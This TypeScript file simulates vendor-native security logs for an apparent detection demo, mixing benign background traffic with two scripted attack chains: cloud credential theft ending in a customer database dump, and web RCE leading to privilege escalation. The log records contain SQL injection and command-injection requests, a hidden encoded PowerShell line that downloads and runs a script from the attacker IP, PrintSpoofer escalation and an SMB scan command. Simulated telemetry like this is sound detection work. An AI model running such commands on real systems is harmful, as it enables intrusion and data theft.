// ─── Multi-source log simulator ──────────────────────────────────────────────
// Emits *vendor-native* raw logs (Okta System Log, CloudTrail, Sysmon, WAF/Nginx,
// pgAudit). They are converted to OCSF-lite by lib/normalizer.ts.
// NOTE: random/time APIs are only ever invoked from effects & event handlers.

import { ASSETS, GEO, IDENTITIES, type GeoPoint, identity } from "./assets";
import type { RawLog } from "./types";

let seq = 0;
export function uid(prefix = ""): string {
  seq = (seq + 1) % 1_000_000;
  return `${prefix}${Math.random().toString(16).slice(2, 10)}${seq.toString(16).padStart(4, "0")}`;
}

const pick = <T,>(arr: readonly T[]): T => arr[Math.floor(Math.random() * arr.length)];
const randInt = (min: number, max: number) => Math.floor(min + Math.random() * (max - min + 1));
const chance = (p: number) => Math.random() < p;

const UA = {
  chrome: "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/537.36 Chrome/131.0 Safari/537.36",
  edge: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Edg/131.0",
  okta: "Okta Verify/9.31.0 (iOS 18.2)",
  python: "python-requests/2.32.3",
  sqlmap: "sqlmap/1.8.11#stable (https://sqlmap.org)",
  nuclei: "Mozilla/5.0 (compatible; Nuclei - Open-source project)",
  curl: "curl/8.6.0",
};

const PUBLIC_CLIENT_IPS = [
  "66.249.70.12", "73.92.144.201", "104.28.40.7", "172.58.12.99", "99.203.17.66", "47.150.22.181",
  "2.28.115.40", "86.12.77.203", "174.63.101.18", "76.104.55.230", "50.47.191.4", "68.183.14.90",
];
const SCANNER_IPS = ["162.142.125.221", "167.94.138.44", "71.6.199.23", "198.235.24.130", "205.210.31.18"];
const HUMAN_USERS = IDENTITIES.filter((i) => i.user !== "svc-etl");

// ─── Background traffic generators ───────────────────────────────────────────

// Scenario victims are excluded from background *logins* so geo-velocity
// baselines are driven by their real (prelude) login, not random noise.
const OKTA_USERS = HUMAN_USERS.filter((i) => i.user !== "j.chen" && i.user !== "s.okafor");

function bgOkta(ts: string): RawLog {
  const who = pick(OKTA_USERS);
  const roll = Math.random();
  const failed = roll < 0.006;
  const eventType = failed
    ? "user.session.start"
    : pick(["user.session.start", "user.authentication.auth_via_mfa", "user.authentication.sso", "user.authentication.sso"]);
  return {
    kind: "okta",
    payload: {
      uuid: uid(),
      published: ts,
      eventType,
      displayMessage: failed ? "User login to Okta" : eventType === "user.authentication.sso" ? "User single sign on to app" : "User login to Okta",
      actor: { alternateId: who.email, displayName: who.display },
      client: {
        ipAddress: who.homeIp,
        userAgent: pick([UA.chrome, UA.edge, UA.okta]),
        geographicalContext: { city: who.home.city, country: who.home.country, geolocation: { lat: who.home.lat, lon: who.home.lon } },
      },
      outcome: failed ? { result: "FAILURE", reason: "INVALID_CREDENTIALS" } : { result: "SUCCESS" },
      target: eventType === "user.authentication.sso" ? pick(["Salesforce", "GitHub", "AWS SSO", "Slack", "Jira"]) : "acme.okta.com",
    },
  };
}

function bgCloudTrail(ts: string): RawLog {
  const svc = chance(0.35);
  const who = svc ? identity("svc-etl")! : pick(HUMAN_USERS);
  const [eventSource, eventName, req] = pick([
    ["ec2.amazonaws.com", "DescribeInstances", { maxResults: 100 }],
    ["s3.amazonaws.com", "GetObject", { bucketName: "acme-analytics", key: `daily/${randInt(1, 28)}.parquet` }],
    ["s3.amazonaws.com", "PutObject", { bucketName: "acme-etl-staging", key: `batch-${randInt(1000, 9999)}.json` }],
    ["sts.amazonaws.com", "AssumeRole", { roleArn: "arn:aws:iam::481920374615:role/ReadOnly" }],
    ["logs.amazonaws.com", "FilterLogEvents", { logGroupName: "/ecs/checkout" }],
    ["kms.amazonaws.com", "Decrypt", { keyId: "alias/app-secrets" }],
    ["iam.amazonaws.com", "ListRoles", {}],
  ] as const);
  return {
    kind: "cloudtrail",
    payload: {
      eventID: uid(),
      eventTime: ts,
      eventSource,
      eventName,
      awsRegion: "us-east-1",
      sourceIPAddress: svc ? "10.0.9.33" : who.homeIp,
      userIdentity: {
        type: svc ? "AssumedRole" : "IAMUser",
        arn: `arn:aws:iam::481920374615:${svc ? "assumed-role/etl-role" : "user"}/${who.user}`,
        userName: who.user,
      },
      requestParameters: { ...req },
    },
  };
}

function bgSysmon(ts: string): RawLog {
  const host = pick(ASSETS.filter((a) => a.hostname.startsWith("wks") || a.hostname.startsWith("web") || a.hostname === "fs-01"));
  const who = pick(HUMAN_USERS);
  const isWeb = host.hostname.startsWith("web");
  const [eventId, image, cmd, parent] = isWeb
    ? pick([
        [3, "C:\\Windows\\System32\\inetsrv\\w3wp.exe", undefined, "C:\\Windows\\System32\\svchost.exe"],
        [1, "C:\\Windows\\System32\\inetsrv\\w3wp.exe", "w3wp.exe -ap \"ShopPool\"", "C:\\Windows\\System32\\svchost.exe"],
      ] as const)
    : pick([
        [1, "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "chrome.exe --type=renderer", "C:\\Windows\\explorer.exe"],
        [1, "C:\\Users\\Public\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe", "Code.exe", "C:\\Windows\\explorer.exe"],
        [1, "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "OUTLOOK.EXE", "C:\\Windows\\explorer.exe"],
        [3, "C:\\Windows\\System32\\svchost.exe", undefined, "C:\\Windows\\System32\\services.exe"],
        [11, "C:\\Windows\\System32\\SearchIndexer.exe", undefined, "C:\\Windows\\System32\\services.exe"],
        [1, "C:\\Windows\\System32\\Teams.exe", "Teams.exe --system-initiated", "C:\\Windows\\explorer.exe"],
      ] as const);
  return {
    kind: "sysmon",
    payload: {
      RecordID: uid(),
      UtcTime: ts,
      EventID: eventId,
      Computer: host.hostname,
      User: isWeb ? "IIS APPPOOL\\ShopPool" : `ACME\\${who.user}`,
      Image: image,
      CommandLine: cmd,
      ParentImage: parent,
      SourceIp: host.ip,
      DestinationIp: eventId === 3 ? pick(["10.0.6.10", "52.96.165.18", "142.250.72.14"]) : undefined,
      DestinationPort: eventId === 3 ? pick([443, 443, 389, 53]) : undefined,
      IntegrityLevel: "Medium",
    },
  };
}

function bgWaf(ts: string): RawLog {
  const scanner = chance(0.015);
  const upstream = pick(["web-01", "web-02", "api-gw-01"]);
  if (scanner) {
    const sqli = chance(0.6);
    return {
      kind: "waf",
      payload: {
        request_id: uid(),
        time_iso8601: ts,
        remote_addr: pick(SCANNER_IPS),
        host: "shop.acme.io",
        upstream_host: upstream,
        request: sqli ? "GET /search?q=1%27%20OR%20%271%27=%271 HTTP/1.1" : "GET /.env HTTP/1.1",
        status: 403,
        http_user_agent: pick([UA.nuclei, UA.sqlmap, UA.python]),
        waf_action: "BLOCK",
        waf_rule_ids: sqli ? ["942100"] : ["930130"],
        waf_rule_msg: sqli ? "SQL Injection Attack Detected via libinjection" : "Restricted File Access Attempt",
      },
    };
  }
  const path = pick(["/", "/api/products?page=2", "/api/cart", "/checkout", "/static/app.js", "/api/products/1842", "/login", "/healthz"]);
  return {
    kind: "waf",
    payload: {
      request_id: uid(),
      time_iso8601: ts,
      remote_addr: pick(PUBLIC_CLIENT_IPS),
      host: "shop.acme.io",
      upstream_host: upstream,
      request: `${path === "/login" ? "POST" : "GET"} ${path} HTTP/2.0`,
      status: chance(0.04) ? 404 : 200,
      http_user_agent: pick([UA.chrome, UA.edge]),
      waf_action: "ALLOW",
      waf_rule_ids: [],
    },
  };
}

function bgPg(ts: string): RawLog {
  const who = pick([identity("svc-etl")!, identity("a.patel")!, identity("m.garcia")!, identity("l.nguyen")!]);
  const [tag, stmt] = pick([
    ["SELECT", "SELECT id, status, total FROM orders WHERE created_at > now() - interval '1 hour'"],
    ["SELECT", "SELECT * FROM products WHERE sku = $1"],
    ["UPDATE", "UPDATE carts SET updated_at = now() WHERE id = $1"],
    ["INSERT", "INSERT INTO events (type, payload) VALUES ($1, $2)"],
    ["SELECT", "SELECT customer_id, sum(total) FROM orders GROUP BY 1"],
  ] as const);
  const bytes = Math.max(2e3, Math.round((who.dbBaseline.mean + (Math.random() - 0.5) * who.dbBaseline.std) / 400));
  return {
    kind: "pgaudit",
    payload: {
      session_id: uid(),
      log_time: ts,
      user_name: who.user,
      database_name: "acme_prod",
      remote_host: who.user === "svc-etl" ? "10.0.9.33" : pick(["10.0.2.15", "10.0.2.16", "10.0.2.30"]),
      server_host: chance(0.7) ? "db-prod-01" : "db-replica-02",
      command_tag: tag,
      statement: stmt,
      rows: randInt(1, 4000),
      bytes_out: bytes,
      error_severity: "LOG",
    },
  };
}

const BG_WEIGHTED: Array<[number, (ts: string) => RawLog]> = [
  [0.2, bgOkta],
  [0.2, bgCloudTrail],
  [0.22, bgSysmon],
  [0.25, bgWaf],
  [0.13, bgPg],
];

export function backgroundLog(ts: string): RawLog {
  let r = Math.random();
  for (const [w, gen] of BG_WEIGHTED) {
    if ((r -= w) <= 0) return gen(ts);
  }
  return bgWaf(ts);
}

// ─── Multi-stage attack scenarios ────────────────────────────────────────────

export type ScenarioId = "A" | "B";

export interface ScenarioStage {
  /** Delay from scenario launch (live mode). */
  liveDelayMs: number;
  /** Offset from T0 (historical replay) in minutes. */
  histOffsetMin: number;
  label: string;
  build: (ts: string) => RawLog;
}

export interface ScenarioDef {
  id: ScenarioId;
  name: string;
  short: string;
  description: string;
  /** Benign context the detection engine already knows (e.g. victim's real login). */
  prelude: (t0: number) => RawLog[];
  stages: ScenarioStage[];
}

export interface CredTheftParams {
  victim: string;
  attackerIp: string;
  attackerGeo: GeoPoint;
  failedAttempts: number;
  policy: string;
  bastion: string;
  db: string;
  dumpBytes: number;
  table: string;
  tag: string;
}

export function credentialTheftScenario(p: CredTheftParams): ScenarioDef {
  const v = identity(p.victim)!;
  const bastion = ASSETS.find((a) => a.hostname === p.bastion)!;
  const okta = (ts: string, ok: boolean): RawLog => ({
    kind: "okta",
    payload: {
      uuid: uid(),
      published: ts,
      eventType: "user.session.start",
      displayMessage: "User login to Okta",
      actor: { alternateId: v.email, displayName: v.display },
      client: {
        ipAddress: p.attackerIp,
        userAgent: UA.python,
        geographicalContext: {
          city: p.attackerGeo.city,
          country: p.attackerGeo.country,
          geolocation: { lat: p.attackerGeo.lat, lon: p.attackerGeo.lon },
        },
      },
      outcome: ok ? { result: "SUCCESS" } : { result: "FAILURE", reason: "INVALID_CREDENTIALS" },
      target: "acme.okta.com",
      scenario: p.tag,
    },
  });

  const failed: ScenarioStage[] = Array.from({ length: p.failedAttempts }, (_, i) => ({
    liveDelayMs: 300 + i * 280,
    histOffsetMin: i * 0.4,
    label: `Failed login #${i + 1}`,
    build: (ts: string) => okta(ts, false),
  }));
  const base = p.failedAttempts * 280 + 300;

  return {
    id: "A",
    name: "Cloud Credential Theft & DB Exfiltration",
    short: "Scenario A",
    description: "IAM impossible-travel login → AWS AttachAdminPolicy → SSH lateral movement to bastion → Postgres bulk dump",
    prelude: (t0) => [
      {
        kind: "okta",
        payload: {
          uuid: uid(),
          published: new Date(t0 - 14 * 60_000).toISOString(),
          eventType: "user.session.start",
          displayMessage: "User login to Okta",
          actor: { alternateId: v.email, displayName: v.display },
          client: {
            ipAddress: v.homeIp,
            userAgent: UA.chrome,
            geographicalContext: { city: v.home.city, country: v.home.country, geolocation: { lat: v.home.lat, lon: v.home.lon } },
          },
          outcome: { result: "SUCCESS" },
          target: "acme.okta.com",
        },
      },
    ],
    stages: [
      ...failed,
      { liveDelayMs: base + 350, histOffsetMin: 3, label: "Impossible-travel login", build: (ts) => okta(ts, true) },
      {
        liveDelayMs: base + 1500,
        histOffsetMin: 9,
        label: "AttachUserPolicy AdministratorAccess",
        build: (ts) => ({
          kind: "cloudtrail",
          payload: {
            eventID: uid(),
            eventTime: ts,
            eventSource: "iam.amazonaws.com",
            eventName: "AttachUserPolicy",
            awsRegion: "us-east-1",
            sourceIPAddress: p.attackerIp,
            userIdentity: { type: "IAMUser", arn: `arn:aws:iam::481920374615:user/${v.user}`, userName: v.user },
            requestParameters: { userName: v.user, policyArn: `arn:aws:iam::aws:policy/${p.policy}` },
            scenario: p.tag,
          },
        }),
      },
      {
        liveDelayMs: base + 2700,
        histOffsetMin: 17,
        label: `SSH lateral movement → ${p.bastion}`,
        build: (ts) => ({
          kind: "sysmon",
          payload: {
            RecordID: uid(),
            UtcTime: ts,
            EventID: 3,
            Computer: p.bastion,
            User: v.user,
            Image: "/usr/sbin/sshd",
            CommandLine: `sshd: ${v.user} [priv] (accepted publickey from ${p.attackerIp})`,
            ParentImage: "/usr/sbin/sshd",
            SourceIp: p.attackerIp,
            DestinationIp: bastion.ip,
            DestinationPort: 22,
            DestinationHostname: p.bastion,
            Tags: ["ssh-inbound", "new-source-for-user"],
            scenario: p.tag,
          },
        }),
      },
      {
        liveDelayMs: base + 4000,
        histOffsetMin: 26,
        label: `Postgres dump ${(p.dumpBytes / 1e9).toFixed(1)} GB`,
        build: (ts) => ({
          kind: "pgaudit",
          payload: {
            session_id: uid(),
            log_time: ts,
            user_name: v.user,
            database_name: "acme_prod",
            remote_host: bastion.ip,
            server_host: p.db,
            command_tag: "COPY",
            statement: `COPY (SELECT * FROM ${p.table}) TO STDOUT WITH CSV HEADER  -- pg_dump --data-only -t ${p.table}`,
            rows: Math.round(p.dumpBytes / 1400),
            bytes_out: p.dumpBytes,
            error_severity: "LOG",
            scenario: p.tag,
          },
        }),
      },
    ],
  };
}

export interface WebRceParams {
  attackerIp: string;
  webHost: string;
  fanout: number;
  tag: string;
  rce: boolean;
}

export function webRceScenario(p: WebRceParams): ScenarioDef {
  const host = ASSETS.find((a) => a.hostname === p.webHost)!;
  return {
    id: "B",
    name: "Web RCE & Ransomware Staging",
    short: "Scenario B",
    description: "WAF SQLi/RCE bypass → web-shell PowerShell execution → privilege escalation → internal SMB scanning",
    prelude: () => [],
    stages: [
      {
        liveDelayMs: 400,
        histOffsetMin: 0,
        label: "SQLi probe blocked",
        build: (ts) => ({
          kind: "waf",
          payload: {
            request_id: uid(),
            time_iso8601: ts,
            remote_addr: p.attackerIp,
            host: "shop.acme.io",
            upstream_host: p.webHost,
            request: "GET /api/products?id=1%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1",
            status: 403,
            http_user_agent: UA.sqlmap,
            waf_action: "BLOCK",
            waf_rule_ids: ["942100", "942190"],
            waf_rule_msg: "SQL Injection Attack Detected via libinjection",
            scenario: p.tag,
          },
        }),
      },
      {
        liveDelayMs: 1300,
        histOffsetMin: 2,
        label: "RCE payload bypasses WAF",
        build: (ts) => ({
          kind: "waf",
          payload: {
            request_id: uid(),
            time_iso8601: ts,
            remote_addr: p.attackerIp,
            host: "shop.acme.io",
            upstream_host: p.webHost,
            request: p.rce
              ? "POST /api/export?template=%24%7BRuntime.exec(%27powershell%20-enc%20SQBFAFgA...%27)%7D HTTP/1.1"
              : "POST /api/products?id=1;EXEC%20xp_cmdshell%20%27powershell%20-enc%20SQBFAFgA%27-- HTTP/1.1",
            status: 200,
            http_user_agent: UA.curl,
            waf_action: "COUNT",
            waf_rule_ids: ["932100", "942350"],
            waf_rule_msg: "Remote Command Execution: Windows Command Injection (anomaly score below block threshold)",
            scenario: p.tag,
          },
        }),
      },
      {
        liveDelayMs: 2300,
        histOffsetMin: 4,
        label: "Encoded PowerShell from w3wp.exe",
        build: (ts) => ({
          kind: "sysmon",
          payload: {
            RecordID: uid(),
            UtcTime: ts,
            EventID: 1,
            Computer: p.webHost,
            User: "IIS APPPOOL\\ShopPool",
            Image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            CommandLine:
              "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA... (IEX DownloadString http://" +
              p.attackerIp +
              "/a.ps1)",
            ParentImage: "C:\\Windows\\System32\\inetsrv\\w3wp.exe",
            SourceIp: host.ip,
            DestinationIp: p.attackerIp,
            DestinationPort: 80,
            IntegrityLevel: "Medium",
            scenario: p.tag,
          },
        }),
      },
      {
        liveDelayMs: 3400,
        histOffsetMin: 7,
        label: "Privilege escalation to SYSTEM",
        build: (ts) => ({
          kind: "sysmon",
          payload: {
            RecordID: uid(),
            UtcTime: ts,
            EventID: 4672,
            Computer: p.webHost,
            User: "NT AUTHORITY\\SYSTEM",
            Image: "C:\\ProgramData\\svc\\PrintSpoofer64.exe",
            CommandLine: "PrintSpoofer64.exe -i -c \"powershell -nop -ep bypass\"",
            ParentImage: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            SourceIp: host.ip,
            IntegrityLevel: "System",
            Tags: ["token-impersonation", "SeImpersonatePrivilege", "SeDebugPrivilege"],
            scenario: p.tag,
          },
        }),
      },
      {
        liveDelayMs: 4600,
        histOffsetMin: 12,
        label: `SMB scan of ${p.fanout} hosts`,
        build: (ts) => ({
          kind: "sysmon",
          payload: {
            RecordID: uid(),
            UtcTime: ts,
            EventID: 3,
            Computer: p.webHost,
            User: "NT AUTHORITY\\SYSTEM",
            Image: "C:\\ProgramData\\svc\\netscan.exe",
            CommandLine: "netscan.exe /range:10.0.0.0/16 /port:445 /shares",
            ParentImage: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            SourceIp: host.ip,
            DestinationIp: "10.0.6.0/24",
            DestinationPort: 445,
            FanOut: p.fanout,
            Tags: ["smb-fanout", "share-enumeration"],
            scenario: p.tag,
          },
        }),
      },
    ],
  };
}

export function liveScenario(id: ScenarioId, tag: string): ScenarioDef {
  return id === "A"
    ? credentialTheftScenario({
        victim: "j.chen",
        attackerIp: "185.220.101.47",
        attackerGeo: GEO.bucharest,
        failedAttempts: 4,
        policy: "AdministratorAccess",
        bastion: "bastion-01",
        db: "db-prod-01",
        dumpBytes: 4.2e9,
        table: "customers",
        tag,
      })
    : webRceScenario({ attackerIp: "45.155.205.233", webHost: "web-01", fanout: 14, tag, rce: true });
}

export const SCENARIO_MENU: Array<{ id: ScenarioId; name: string; description: string; chain: string[] }> = [
  {
    id: "A",
    name: "Cloud Credential Theft & DB Exfiltration",
    description: "Stolen Okta creds used from a TOR exit node to seize AWS admin and dump the customer DB.",
    chain: ["IAM impossible travel", "AttachAdminPolicy", "SSH → bastion", "4.2 GB pg_dump"],
  },
  {
    id: "B",
    name: "Web RCE & Ransomware Staging",
    description: "Storefront RCE drops a web shell that escalates to SYSTEM and scans SMB shares.",
    chain: ["WAF SQLi/RCE", "PowerShell -enc", "Priv-Esc → SYSTEM", "SMB scan"],
  },
];
